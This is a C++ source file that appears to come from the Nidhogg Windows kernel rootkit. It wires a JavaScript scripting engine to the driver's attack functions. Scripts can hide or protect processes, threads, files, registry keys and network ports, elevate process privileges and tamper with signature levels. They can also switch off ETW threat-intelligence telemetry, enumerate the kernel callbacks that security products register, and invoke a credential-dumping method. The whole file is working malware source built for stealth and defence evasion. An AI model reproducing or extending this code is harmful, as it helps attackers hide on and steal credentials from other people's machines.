#include "pch.h"
#include "ScriptBindings.h"
#include "ScriptEngine.h"
#include "IoctlShared.h"
#include "ProcessHandler.h"
#include "ThreadHandler.h"
#include "FileHandler.h"
#include "RegistryHandler.h"
#include "NetworkHandler.h"
#include "AntiAnalysisHandler.h"
#include "ScriptBindingsExtended.h"
#include "NidhoggConfig.h"
#include "MemoryAllocator.hpp"

namespace {
	constexpr SIZE_T MaxListItems = 128;
	constexpr ULONG ScriptPoolTag = 'hdiN';

	class RootedValue {
		JSContext* context;
		JSGCRef reference{};
	public:
		RootedValue(JSContext* ctx, JSValue value) : context(ctx) {
			*JS_AddGCRef(ctx, &reference) = value;
		}
		~RootedValue() { JS_DeleteGCRef(context, &reference); }
		RootedValue(const RootedValue&) = delete;
		RootedValue& operator=(const RootedValue&) = delete;
		JSValue Get() const { return reference.val; }
	};

	bool SetProperty(JSContext* ctx, JSValue object, const char* name, JSValue value) {
		return !JS_IsException(value) && !JS_IsException(JS_SetPropertyStr(ctx, object, name, value));
	}

	bool SetItem(JSContext* ctx, JSValue array, SIZE_T index, JSValue value) {
		return !JS_IsException(value) && !JS_IsException(JS_SetPropertyUint32(ctx, array,
			static_cast<uint32_t>(index), value));
	}

	JSValue NewWideString(JSContext* ctx, const WCHAR* source, SIZE_T capacity) {
		SIZE_T length = wcsnlen_s(source, capacity);
		if (length >= capacity)
			return JS_ThrowInternalError(ctx, "unterminated Nidhogg string");
		CHAR text[REG_VALUE_LEN * 3]{};
		ULONG written = 0;
		if (!NT_SUCCESS(RtlUnicodeToUTF8N(text, sizeof(text), &written, source,
			static_cast<ULONG>(length * sizeof(WCHAR)))))
			return JS_ThrowInternalError(ctx, "Nidhogg string conversion failed");
		return JS_NewStringLen(ctx, text, written);
	}

	JSValue NewAddress(JSContext* ctx, ULONG_PTR address) {
		CHAR text[19] = "0x0000000000000000";
		constexpr CHAR digits[] = "0123456789abcdef";
		for (int index = 17; index >= 2; --index) {
			text[index] = digits[address & 0xf];
			address >>= 4;
		}
		return JS_NewStringLen(ctx, text, sizeof(text) - 1);
	}

	JSValue NewDriverName(JSContext* ctx, const CHAR* name) {
		SIZE_T length = strnlen_s(name, MAX_DRIVER_PATH);
		return length == MAX_DRIVER_PATH ?
			JS_ThrowInternalError(ctx, "unterminated driver name") :
			JS_NewStringLen(ctx, name, length);
	}

	JSValue ListCallbacks(JSContext* ctx, MquickjsNidhoggMethod method, ULONG type) {
		if (!NidhoggAntiAnalysisHandler || ScriptDeadlineExceeded())
			return JS_ThrowInternalError(ctx, "callback listing unavailable");
		SIZE_T count = 0;
		NTSTATUS status = STATUS_INVALID_PARAMETER;
		if (method == MQUICKJS_NIDHOGG_LIST_OBCALLBACKS) {
			IoctlCallbackList<ObCallback> list{};
			list.Type = static_cast<CallbackType>(type);
			status = NidhoggAntiAnalysisHandler->ListObCallbacks(&list, KernelMode);
			count = list.Count;
		} else if (method == MQUICKJS_NIDHOGG_LIST_PSROUTINES) {
			IoctlCallbackList<PsRoutine> list{};
			list.Type = static_cast<CallbackType>(type);
			status = NidhoggAntiAnalysisHandler->ListPsNotifyRoutines(&list, KernelMode);
			count = list.Count;
		} else {
			IoctlCallbackList<CmCallback> list{};
			list.Type = CmRegistryType;
			status = NidhoggAntiAnalysisHandler->ListRegistryCallbacks(&list, KernelMode);
			count = list.Count;
		}
		if (!NT_SUCCESS(status))
			return JS_ThrowInternalError(ctx, "callback listing failed: 0x%08X", status);
		if (count > MaxListItems)
			return JS_ThrowRangeError(ctx, "Nidhogg list exceeds limit");
		SIZE_T itemSize = method == MQUICKJS_NIDHOGG_LIST_OBCALLBACKS ? sizeof(ObCallback) :
			method == MQUICKJS_NIDHOGG_LIST_PSROUTINES ? sizeof(PsRoutine) : sizeof(CmCallback);
		PVOID storage = count ? AllocateMemory<PVOID>(count * itemSize) : nullptr;
		if (count && !storage)
			return JS_ThrowOutOfMemory(ctx);
		if (storage) RtlZeroMemory(storage, count * itemSize);
		SIZE_T actualCount = count;
		if (count && method == MQUICKJS_NIDHOGG_LIST_OBCALLBACKS) {
			IoctlCallbackList<ObCallback> list{};
			list.Type = static_cast<CallbackType>(type);
			list.Count = count;
			list.Callbacks = static_cast<ObCallback*>(storage);
			status = NidhoggAntiAnalysisHandler->ListObCallbacks(&list, KernelMode);
			actualCount = list.Count;
		} else if (count && method == MQUICKJS_NIDHOGG_LIST_PSROUTINES) {
			IoctlCallbackList<PsRoutine> list{};
			list.Type = static_cast<CallbackType>(type);
			list.Count = count;
			list.Callbacks = static_cast<PsRoutine*>(storage);
			status = NidhoggAntiAnalysisHandler->ListPsNotifyRoutines(&list, KernelMode);
			actualCount = list.Count;
		} else if (count) {
			IoctlCallbackList<CmCallback> list{};
			list.Type = CmRegistryType;
			list.Count = count;
			list.Callbacks = static_cast<CmCallback*>(storage);
			status = NidhoggAntiAnalysisHandler->ListRegistryCallbacks(&list, KernelMode);
			actualCount = list.Count;
		}
		if (!NT_SUCCESS(status) || actualCount != count) {
			if (storage) ExFreePoolWithTag(storage, ScriptPoolTag);
			return JS_ThrowInternalError(ctx, "callback list changed during read");
		}
		RootedValue result(ctx, JS_NewArray(ctx, static_cast<int>(count)));
		bool failed = JS_IsException(result.Get());
		for (SIZE_T i = 0; i < count && !failed; ++i) {
			RootedValue entry(ctx, JS_NewObject(ctx));
			failed = JS_IsException(entry.Get());
			if (failed) break;
			if (method == MQUICKJS_NIDHOGG_LIST_OBCALLBACKS) {
				const ObCallback& item = static_cast<ObCallback*>(storage)[i];
				failed = !SetProperty(ctx, entry.Get(), "preOperation", NewAddress(ctx, reinterpret_cast<ULONG_PTR>(item.PreOperation))) ||
					!SetProperty(ctx, entry.Get(), "postOperation", NewAddress(ctx, reinterpret_cast<ULONG_PTR>(item.PostOperation))) ||
					!SetProperty(ctx, entry.Get(), "driverName", NewDriverName(ctx, item.DriverName));
			} else if (method == MQUICKJS_NIDHOGG_LIST_PSROUTINES) {
				const PsRoutine& item = static_cast<PsRoutine*>(storage)[i];
				failed = !SetProperty(ctx, entry.Get(), "callbackAddress", NewAddress(ctx, item.CallbackAddress)) ||
					!SetProperty(ctx, entry.Get(), "driverName", NewDriverName(ctx, item.DriverName));
			} else {
				const CmCallback& item = static_cast<CmCallback*>(storage)[i];
				failed = !SetProperty(ctx, entry.Get(), "callbackAddress", NewAddress(ctx, item.CallbackAddress)) ||
					!SetProperty(ctx, entry.Get(), "context", NewAddress(ctx, item.Context)) ||
					!SetProperty(ctx, entry.Get(), "driverName", NewDriverName(ctx, item.DriverName));
			}
			if (!failed) failed = !SetItem(ctx, result.Get(), i, entry.Get());
		}
		if (storage) ExFreePoolWithTag(storage, ScriptPoolTag);
		if (failed) return JS_EXCEPTION;
		return ScriptDeadlineExceeded() ? JS_ThrowInternalError(ctx, "script deadline exceeded") : result.Get();
	}

	JSValue ListDisabledCallbacks(JSContext* ctx) {
		if (!NidhoggAntiAnalysisHandler || ScriptDeadlineExceeded())
			return JS_ThrowInternalError(ctx, "callback listing unavailable");
		const SIZE_T headerSize = FIELD_OFFSET(IoctlDisabledCallbackList, Callbacks);
		const SIZE_T bytes = headerSize + MaxListItems * sizeof(IoctlDisabledCallbackEntry);
		auto list = AllocateMemory<IoctlDisabledCallbackList*>(bytes);
		if (!list) return JS_ThrowOutOfMemory(ctx);
		SIZE_T written = 0;
		NTSTATUS status = NidhoggAntiAnalysisHandler->ListDisabledCallbacks(list, MaxListItems, &written);
		if (!NT_SUCCESS(status) || list->Count > MaxListItems || written > bytes) {
			ExFreePoolWithTag(list, ScriptPoolTag);
			return JS_ThrowRangeError(ctx, "Nidhogg disabled callback list failed or exceeds limit");
		}
		RootedValue result(ctx, JS_NewArray(ctx, static_cast<int>(list->Count)));
		bool failed = JS_IsException(result.Get());
		for (SIZE_T i = 0; i < list->Count && !failed; ++i) {
			RootedValue entry(ctx, JS_NewObject(ctx));
			failed = JS_IsException(entry.Get()) ||
				!SetProperty(ctx, entry.Get(), "type", JS_NewUint32(ctx, list->Callbacks[i].Type)) ||
				!SetProperty(ctx, entry.Get(), "callbackAddress", NewAddress(ctx, list->Callbacks[i].CallbackAddress)) ||
				!SetItem(ctx, result.Get(), i, entry.Get());
		}
		ExFreePoolWithTag(list, ScriptPoolTag);
		if (failed) return JS_EXCEPTION;
		return ScriptDeadlineExceeded() ? JS_ThrowInternalError(ctx, "script deadline exceeded") : result.Get();
	}

	JSValue ListFiles(JSContext* ctx) {
		if (!Features.FileProtection || !NidhoggFileHandler)
			return JS_ThrowInternalError(ctx, "file protection unavailable");
		if (ScriptDeadlineExceeded())
			return JS_ThrowInternalError(ctx, "script deadline exceeded");
		IoctlFileList list{};
		list.Type = FileType::Protected;
		if (!NidhoggFileHandler->ListProtectedFiles(&list, KernelMode))
			return JS_ThrowInternalError(ctx, "Nidhogg file list failed");
		SIZE_T count = list.Count;
		if (count > MaxListItems)
			return JS_ThrowRangeError(ctx, "Nidhogg list exceeds limit");
		SIZE_T bytes = count * (sizeof(WCHAR*) + MAX_PATH * sizeof(WCHAR));
		PVOID storage = count ? AllocateMemory<PVOID>(bytes) : nullptr;
		if (count && !storage)
			return JS_ThrowOutOfMemory(ctx);
		if (count) {
			list.Files = static_cast<WCHAR**>(storage);
			WCHAR* strings = reinterpret_cast<WCHAR*>(list.Files + count);
			RtlZeroMemory(storage, bytes);
			for (SIZE_T i = 0; i < count; ++i)
				list.Files[i] = strings + i * MAX_PATH;
			if (!NidhoggFileHandler->ListProtectedFiles(&list, KernelMode) || list.Count != count) {
				ExFreePoolWithTag(storage, ScriptPoolTag);
				return JS_ThrowInternalError(ctx, "Nidhogg file list changed during read");
			}
		}
		RootedValue result(ctx, JS_NewArray(ctx, static_cast<int>(count)));
		bool failed = JS_IsException(result.Get());
		for (SIZE_T i = 0; i < count && !failed; ++i) {
			JSValue value = NewWideString(ctx, list.Files[i], MAX_PATH);
			failed = !SetItem(ctx, result.Get(), i, value);
		}
		if (storage)
			ExFreePoolWithTag(storage, ScriptPoolTag);
		if (failed) return JS_EXCEPTION;
		return ScriptDeadlineExceeded() ? JS_ThrowInternalError(ctx, "script deadline exceeded") : result.Get();
	}

	JSValue ListRegistry(JSContext* ctx, ULONG type) {
		if (!Features.RegistryFeatures || !NidhoggRegistryHandler)
			return JS_ThrowInternalError(ctx, "registry features unavailable");
		IoctlRegistryList list{};
		list.Type = static_cast<RegItemType>(type);
		if (ScriptDeadlineExceeded() || !NidhoggRegistryHandler->ListRegistryItems(&list, KernelMode))
			return JS_ThrowInternalError(ctx, "Nidhogg registry list failed");
		SIZE_T count = list.Count;
		if (count > MaxListItems)
			return JS_ThrowRangeError(ctx, "Nidhogg list exceeds limit");
		list.Items = count ? AllocateMemory<IoctlRegItem*>(count * sizeof(IoctlRegItem)) : nullptr;
		if (count && !list.Items)
			return JS_ThrowOutOfMemory(ctx);
		if (count) {
			RtlZeroMemory(list.Items, count * sizeof(IoctlRegItem));
			if (!NidhoggRegistryHandler->ListRegistryItems(&list, KernelMode) || list.Count != count) {
				ExFreePoolWithTag(list.Items, ScriptPoolTag);
				return JS_ThrowInternalError(ctx, "Nidhogg registry list changed during read");
			}
		}
		RootedValue result(ctx, JS_NewArray(ctx, static_cast<int>(count)));
		bool failed = JS_IsException(result.Get());
		for (SIZE_T i = 0; i < count && !failed; ++i) {
			RootedValue entry(ctx, JS_NewObject(ctx));
			failed = JS_IsException(entry.Get()) ||
				!SetProperty(ctx, entry.Get(), "type", JS_NewUint32(ctx, static_cast<ULONG>(list.Items[i].Type))) ||
				!SetProperty(ctx, entry.Get(), "keyPath", NewWideString(ctx, list.Items[i].KeyPath, REG_KEY_LEN));
			if (!failed && (list.Items[i].Type == RegItemType::ProtectedValue || list.Items[i].Type == RegItemType::HiddenValue))
				failed = !SetProperty(ctx, entry.Get(), "valueName", NewWideString(ctx, list.Items[i].ValueName, REG_VALUE_LEN));
			if (!failed) failed = !SetItem(ctx, result.Get(), i, entry.Get());
		}
		if (list.Items)
			ExFreePoolWithTag(list.Items, ScriptPoolTag);
		if (failed) return JS_EXCEPTION;
		return ScriptDeadlineExceeded() ? JS_ThrowInternalError(ctx, "script deadline exceeded") : result.Get();
	}

	JSValue ListPorts(JSContext* ctx, ULONG type) {
		IoctlHiddenPorts list{};
		list.Type = static_cast<PortType>(type);
		if (ScriptDeadlineExceeded() || !NidhoggNetworkHandler->ListHiddenPorts(&list, KernelMode))
			return JS_ThrowInternalError(ctx, "Nidhogg port list failed");
		SIZE_T count = list.Count;
		if (count > MaxListItems)
			return JS_ThrowRangeError(ctx, "Nidhogg list exceeds limit");
		list.Ports = count ? AllocateMemory<IoctlHiddenPortEntry*>(count * sizeof(IoctlHiddenPortEntry)) : nullptr;
		if (count && !list.Ports)
			return JS_ThrowOutOfMemory(ctx);
		if (count && (!NidhoggNetworkHandler->ListHiddenPorts(&list, KernelMode) || list.Count != count)) {
			ExFreePoolWithTag(list.Ports, ScriptPoolTag);
			return JS_ThrowInternalError(ctx, "Nidhogg port list changed during read");
		}
		RootedValue result(ctx, JS_NewArray(ctx, static_cast<int>(count)));
		bool failed = JS_IsException(result.Get());
		for (SIZE_T i = 0; i < count && !failed; ++i) {
			RootedValue entry(ctx, JS_NewObject(ctx));
			failed = JS_IsException(entry.Get()) ||
				!SetProperty(ctx, entry.Get(), "port", JS_NewUint32(ctx, list.Ports[i].Port)) ||
				!SetProperty(ctx, entry.Get(), "remote", JS_NewBool(list.Ports[i].Remote)) ||
				!SetItem(ctx, result.Get(), i, entry.Get());
		}
		if (list.Ports)
			ExFreePoolWithTag(list.Ports, ScriptPoolTag);
		if (failed) return JS_EXCEPTION;
		return ScriptDeadlineExceeded() ? JS_ThrowInternalError(ctx, "script deadline exceeded") : result.Get();
	}

	JSValue InvalidArgs(JSContext* ctx) {
		return JS_ThrowTypeError(ctx, "invalid Nidhogg method arguments");
	}

	bool GetUint32(JSContext* ctx, JSValue object, const char* name, ULONG& result) {
		JSValue value = JS_GetPropertyStr(ctx, object, name);
		if (JS_IsException(value) || !JS_IsNumber(ctx, value))
			return false;
		double number = 0;
		if (JS_ToNumber(ctx, &number, value) || !(number >= 0.0 && number <= 4294967295.0))
			return false;
		ULONG converted = static_cast<ULONG>(number);
		if (static_cast<double>(converted) != number)
			return false;
		result = converted;
		return true;
	}

	bool GetBool(JSContext* ctx, JSValue object, const char* name, bool& result) {
		JSValue value = JS_GetPropertyStr(ctx, object, name);
		if (JS_IsException(value) || !JS_IsBool(value))
			return false;
		result = value == JS_TRUE;
		return true;
	}

	bool GetAnsi(JSContext* ctx, JSValue object, const char* name, CHAR* result, SIZE_T capacity) {
		JSValue value = JS_GetPropertyStr(ctx, object, name);
		if (JS_IsException(value) || !JS_IsString(ctx, value))
			return false;
		JSCStringBuf buffer{};
		size_t length = 0;
		const char* string = JS_ToCStringLen(ctx, &length, value, &buffer);
		if (!string || length == 0 || length >= capacity || memchr(string, 0, length))
			return false;
		RtlCopyMemory(result, string, length);
		result[length] = 0;
		return true;
	}

	bool GetWide(JSContext* ctx, JSValue object, const char* name, WCHAR* result, SIZE_T capacity) {
		JSValue value = JS_GetPropertyStr(ctx, object, name);
		if (JS_IsException(value) || !JS_IsString(ctx, value))
			return false;
		JSCStringBuf buffer{};
		size_t length = 0;
		const char* string = JS_ToCStringLen(ctx, &length, value, &buffer);
		if (!string || length == 0 || length > MAXUSHORT || memchr(string, 0, length))
			return false;
		ULONG written = 0;
		if (!NT_SUCCESS(RtlUTF8ToUnicodeN(result, static_cast<ULONG>((capacity - 1) * sizeof(WCHAR)),
			&written, string, static_cast<ULONG>(length))) || written == 0)
			return false;
		result[written / sizeof(WCHAR)] = 0;
		return true;
	}

	NTSTATUS Call(PDEVICE_OBJECT device, ULONG code, void* input, ULONG inputLength,
		void* output = nullptr, ULONG outputLength = 0) {
		KEVENT event{};
		IO_STATUS_BLOCK ioStatus{};
		KeInitializeEvent(&event, NotificationEvent, FALSE);
		PIRP irp = IoBuildDeviceIoControlRequest(code, device, input, inputLength,
			output, outputLength, FALSE, &event, &ioStatus);
		if (!irp)
			return STATUS_INSUFFICIENT_RESOURCES;
		NTSTATUS status = IoCallDriver(device, irp);
		if (status == STATUS_PENDING) {
			KeWaitForSingleObject(&event, Executive, KernelMode, FALSE, nullptr);
			status = ioStatus.Status;
		}
		return NT_SUCCESS(status) ? ioStatus.Status : status;
	}

	JSValue CallStatus(JSContext* ctx, PDEVICE_OBJECT device, ULONG code, void* input, ULONG size) {
		if (ScriptDeadlineExceeded())
			return JS_ThrowInternalError(ctx, "script deadline exceeded");
		NTSTATUS status = Call(device, code, input, size);
		if (ScriptDeadlineExceeded())
			return JS_ThrowInternalError(ctx, "script deadline exceeded");
		if (!NT_SUCCESS(status))
			return JS_ThrowInternalError(ctx, "Nidhogg operation failed: 0x%08X", status);
		return JS_TRUE;
	}

	JSValue ListIds(JSContext* ctx, ULONG type, bool threads) {
		ULONG* ids = nullptr;
		SIZE_T count = 0;
		bool success = false;
		if (ScriptDeadlineExceeded())
			return JS_ThrowInternalError(ctx, "script deadline exceeded");
		if (threads) {
			IoctlThreadList list{};
			list.Type = static_cast<ThreadType>(type);
			if (type == static_cast<ULONG>(ThreadType::Protected) && !Features.ThreadProtection)
				return JS_ThrowInternalError(ctx, "thread protection unavailable");
			success = type == static_cast<ULONG>(ThreadType::Protected) ?
				NidhoggThreadHandler->ListProtectedThreads(&list, KernelMode) :
				NidhoggThreadHandler->ListHiddenThreads(&list, KernelMode);
			count = list.Count;
		} else {
			IoctlProcessList list{};
			list.Type = static_cast<ProcessType>(type);
			if (type == static_cast<ULONG>(ProcessType::Protected) && !Features.ProcessProtection)
				return JS_ThrowInternalError(ctx, "process protection unavailable");
			success = type == static_cast<ULONG>(ProcessType::Protected) ?
				NidhoggProcessHandler->ListProtectedProcesses(&list, KernelMode) :
				NidhoggProcessHandler->ListHiddenProcesses(&list, KernelMode);
			count = list.Count;
		}
		if (!success)
			return JS_ThrowInternalError(ctx, "Nidhogg list failed");
		if (count > MaxListItems)
			return JS_ThrowRangeError(ctx, "Nidhogg list exceeds limit");
		if (count) {
			ids = AllocateMemory<ULONG*>(count * sizeof(ULONG));
			if (!ids)
				return JS_ThrowOutOfMemory(ctx);
			if (threads) {
				IoctlThreadList list{};
				list.Type = static_cast<ThreadType>(type);
				list.Count = count;
				list.Threads = ids;
				success = type == static_cast<ULONG>(ThreadType::Protected) ?
					NidhoggThreadHandler->ListProtectedThreads(&list, KernelMode) :
					NidhoggThreadHandler->ListHiddenThreads(&list, KernelMode);
				if (list.Count != count) success = false;
			} else {
				IoctlProcessList list{};
				list.Type = static_cast<ProcessType>(type);
				list.Count = count;
				list.Processes = ids;
				success = type == static_cast<ULONG>(ProcessType::Protected) ?
					NidhoggProcessHandler->ListProtectedProcesses(&list, KernelMode) :
					NidhoggProcessHandler->ListHiddenProcesses(&list, KernelMode);
				if (list.Count != count) success = false;
			}
			if (!success) {
				ExFreePoolWithTag(ids, 'hdiN');
				return JS_ThrowInternalError(ctx, "Nidhogg list changed during read");
			}
		}
		JSValue result = JS_NewArray(ctx, static_cast<int>(count));
		for (SIZE_T i = 0; i < count && !JS_IsException(result); ++i)
			JS_SetPropertyUint32(ctx, result, static_cast<uint32_t>(i), JS_NewUint32(ctx, ids[i]));
		if (ids)
			ExFreePoolWithTag(ids, 'hdiN');
		return ScriptDeadlineExceeded() ? JS_ThrowInternalError(ctx, "script deadline exceeded") : result;
	}
}

JSValue ScriptBindingsDispatch(JSContext* ctx, void* opaque, MquickjsNidhoggMethod method,
	int argc, JSValue* argv) {
	const bool noArgument = method == MQUICKJS_NIDHOGG_DUMP_CREDENTIALS ||
		method == MQUICKJS_NIDHOGG_LIST_REGCALLBACKS ||
		method == MQUICKJS_NIDHOGG_LIST_DISABLED_CALLBACKS;
	if (!opaque || argc != (noArgument ? 0 : 1) || (argc && JS_IsException(argv[0])))
		return InvalidArgs(ctx);
	PDEVICE_OBJECT device = static_cast<PDEVICE_OBJECT>(opaque);
	JSValue argument = argc ? argv[0] : JS_UNDEFINED;
	ULONG type = 0;
	bool enabled = false;
	IoctlProcessEntry process{};
	IoctlThreadEntry thread{};
	switch (method) {
	case MQUICKJS_NIDHOGG_PROTECT_UNPROTECT_PROCESS:
	case MQUICKJS_NIDHOGG_HIDE_UNHIDE_PROCESS:
		if (!GetUint32(ctx, argument, "pid", process.Pid) || process.Pid == 0 ||
			!GetBool(ctx, argument, "enabled", process.Protect))
			return InvalidArgs(ctx);
		return CallStatus(ctx, device, method == MQUICKJS_NIDHOGG_PROTECT_UNPROTECT_PROCESS ?
			IOCTL_PROTECT_UNPROTECT_PROCESS : IOCTL_HIDE_UNHIDE_PROCESS, &process, sizeof(process));
	case MQUICKJS_NIDHOGG_ELEVATE_PROCESS:
		if (!GetUint32(ctx, argument, "pid", process.Pid) || process.Pid == 0)
			return InvalidArgs(ctx);
		return CallStatus(ctx, device, IOCTL_ELEVATE_PROCESS, &process.Pid, sizeof(process.Pid));
	case MQUICKJS_NIDHOGG_CLEAR_PROCESSES:
	case MQUICKJS_NIDHOGG_LIST_PROCESSES:
		if (!GetUint32(ctx, argument, "type", type) || type > static_cast<ULONG>(ProcessType::All))
			return InvalidArgs(ctx);
		if (method == MQUICKJS_NIDHOGG_LIST_PROCESSES) {
			if (type == static_cast<ULONG>(ProcessType::All)) return InvalidArgs(ctx);
			return ListIds(ctx, type, false);
		}
		return CallStatus(ctx, device, IOCTL_CLEAR_PROCESSES, &type, sizeof(type));
	case MQUICKJS_NIDHOGG_SET_PROCESS_SIGNATURE_LEVEL: {
		IoctlProcessSignature signature{};
		ULONG signer = 0, level = 0;
		if (!GetUint32(ctx, argument, "pid", signature.Pid) || signature.Pid == 0 ||
			!GetUint32(ctx, argument, "signerType", level) || level > MAXUCHAR ||
			!GetUint32(ctx, argument, "signatureSigner", signer) || signer > MAXUCHAR)
			return InvalidArgs(ctx);
		signature.SignerType = static_cast<UCHAR>(level);
		signature.SignatureSigner = static_cast<UCHAR>(signer);
		return CallStatus(ctx, device, IOCTL_SET_PROCESS_SIGNATURE_LEVEL, &signature, sizeof(signature));
	}
	case MQUICKJS_NIDHOGG_PROTECT_UNPROTECT_THREAD:
	case MQUICKJS_NIDHOGG_HIDE_UNHIDE_THREAD:
		if (!GetUint32(ctx, argument, "tid", thread.Tid) || thread.Tid == 0 ||
			!GetBool(ctx, argument, "enabled", thread.Protect))
			return InvalidArgs(ctx);
		return CallStatus(ctx, device, method == MQUICKJS_NIDHOGG_PROTECT_UNPROTECT_THREAD ?
			IOCTL_PROTECT_UNPROTECT_THREAD : IOCTL_HIDE_UNHIDE_THREAD, &thread, sizeof(thread));
	case MQUICKJS_NIDHOGG_CLEAR_THREADS:
	case MQUICKJS_NIDHOGG_LIST_THREADS:
		if (!GetUint32(ctx, argument, "type", type) || type > static_cast<ULONG>(ThreadType::All))
			return InvalidArgs(ctx);
		if (method == MQUICKJS_NIDHOGG_LIST_THREADS) {
			if (type == static_cast<ULONG>(ThreadType::All)) return InvalidArgs(ctx);
			return ListIds(ctx, type, true);
		}
		return CallStatus(ctx, device, IOCTL_CLEAR_THREADS, &type, sizeof(type));
	case MQUICKJS_NIDHOGG_PROTECT_UNPROTECT_FILE: {
		WCHAR path[MAX_PATH]{};
		IoctlFileItem item{};
		if (!GetWide(ctx, argument, "path", path, MAX_PATH) ||
			!GetBool(ctx, argument, "enabled", item.Protect))
			return InvalidArgs(ctx);
		item.FilePath = path;
		return CallStatus(ctx, device, IOCTL_PROTECT_UNPROTECT_FILE, &item, sizeof(item));
	}
	case MQUICKJS_NIDHOGG_CLEAR_PROTECTED_FILES:
		if (!GetUint32(ctx, argument, "type", type) || type > static_cast<ULONG>(FileType::All))
			return InvalidArgs(ctx);
		return CallStatus(ctx, device, IOCTL_CLEAR_PROTECTED_FILES, &type, sizeof(type));
	case MQUICKJS_NIDHOGG_LIST_FILES:
		if (!GetUint32(ctx, argument, "type", type) || type != static_cast<ULONG>(FileType::Protected))
			return InvalidArgs(ctx);
		return ListFiles(ctx);
	case MQUICKJS_NIDHOGG_PROTECT_HIDE_REGITEM:
	case MQUICKJS_NIDHOGG_UNPROTECT_UNHIDE_REGITEM: {
		IoctlRegItem item{};
		if (!GetUint32(ctx, argument, "type", type) || type > static_cast<ULONG>(RegItemType::HiddenValue) ||
			!GetWide(ctx, argument, "keyPath", item.KeyPath, REG_KEY_LEN))
			return InvalidArgs(ctx);
		item.Type = static_cast<RegItemType>(type);
		if ((item.Type == RegItemType::ProtectedValue || item.Type == RegItemType::HiddenValue) &&
			!GetWide(ctx, argument, "valueName", item.ValueName, REG_VALUE_LEN))
			return InvalidArgs(ctx);
		return CallStatus(ctx, device, method == MQUICKJS_NIDHOGG_PROTECT_HIDE_REGITEM ?
			IOCTL_PROTECT_HIDE_REGITEM : IOCTL_UNPROTECT_UNHIDE_REGITEM, &item, sizeof(item));
	}
	case MQUICKJS_NIDHOGG_CLEAR_REGITEMS:
		if (!GetUint32(ctx, argument, "type", type) || type > static_cast<ULONG>(RegItemType::HiddenValue))
			return InvalidArgs(ctx);
		return CallStatus(ctx, device, IOCTL_CLEAR_REGITEMS, &type, sizeof(type));
	case MQUICKJS_NIDHOGG_LIST_REGITEMS:
		if (!GetUint32(ctx, argument, "type", type) || type > static_cast<ULONG>(RegItemType::HiddenValue))
			return InvalidArgs(ctx);
		return ListRegistry(ctx, type);
	case MQUICKJS_NIDHOGG_ENABLE_DISABLE_ETWTI:
		if (!GetBool(ctx, argument, "enabled", enabled)) return InvalidArgs(ctx);
		return CallStatus(ctx, device, IOCTL_ENABLE_DISABLE_ETWTI, &enabled, sizeof(enabled));
	case MQUICKJS_NIDHOGG_HIDE_UNHIDE_PORT: {
		IoctlHiddenPort port{};
		if (!GetUint32(ctx, argument, "type", type) || type > static_cast<ULONG>(PortType::UDP) ||
			!GetBool(ctx, argument, "enabled", port.Hide) ||
			!GetBool(ctx, argument, "remote", port.Remote))
			return InvalidArgs(ctx);
		ULONG number = 0;
		if (!GetUint32(ctx, argument, "port", number) || number == 0 || number > MAXUSHORT)
			return InvalidArgs(ctx);
		port.Type = static_cast<PortType>(type);
		port.Port = static_cast<USHORT>(number);
		return CallStatus(ctx, device, IOCTL_HIDE_UNHIDE_PORT, &port, sizeof(port));
	}
	case MQUICKJS_NIDHOGG_CLEAR_HIDDEN_PORTS:
		if (!GetUint32(ctx, argument, "type", type) || type > static_cast<ULONG>(PortType::All))
			return InvalidArgs(ctx);
		return CallStatus(ctx, device, IOCTL_CLEAR_HIDDEN_PORTS, &type, sizeof(type));
	case MQUICKJS_NIDHOGG_LIST_HIDDEN_PORTS:
		if (!GetUint32(ctx, argument, "type", type) || type > static_cast<ULONG>(PortType::UDP))
			return InvalidArgs(ctx);
		return ListPorts(ctx, type);
	case MQUICKJS_NIDHOGG_LIST_OBCALLBACKS:
		if (!GetUint32(ctx, argument, "type", type) || type > ObThreadType)
			return InvalidArgs(ctx);
		return ListCallbacks(ctx, method, type);
	case MQUICKJS_NIDHOGG_LIST_PSROUTINES:
		if (!GetUint32(ctx, argument, "type", type) || type < PsCreateProcessTypeEx || type > PsImageLoadType)
			return InvalidArgs(ctx);
		return ListCallbacks(ctx, method, type);
	case MQUICKJS_NIDHOGG_LIST_REGCALLBACKS:
		return ListCallbacks(ctx, method, CmRegistryType);
	case MQUICKJS_NIDHOGG_LIST_DISABLED_CALLBACKS:
		return ListDisabledCallbacks(ctx);
	default:
		{
			JSValue result = ScriptBindingsExtended(ctx, device, method, argument);
			return JS_IsUndefined(result) ?
				JS_ThrowInternalError(ctx, "Nidhogg method is unavailable") : result;
		}
	}
}
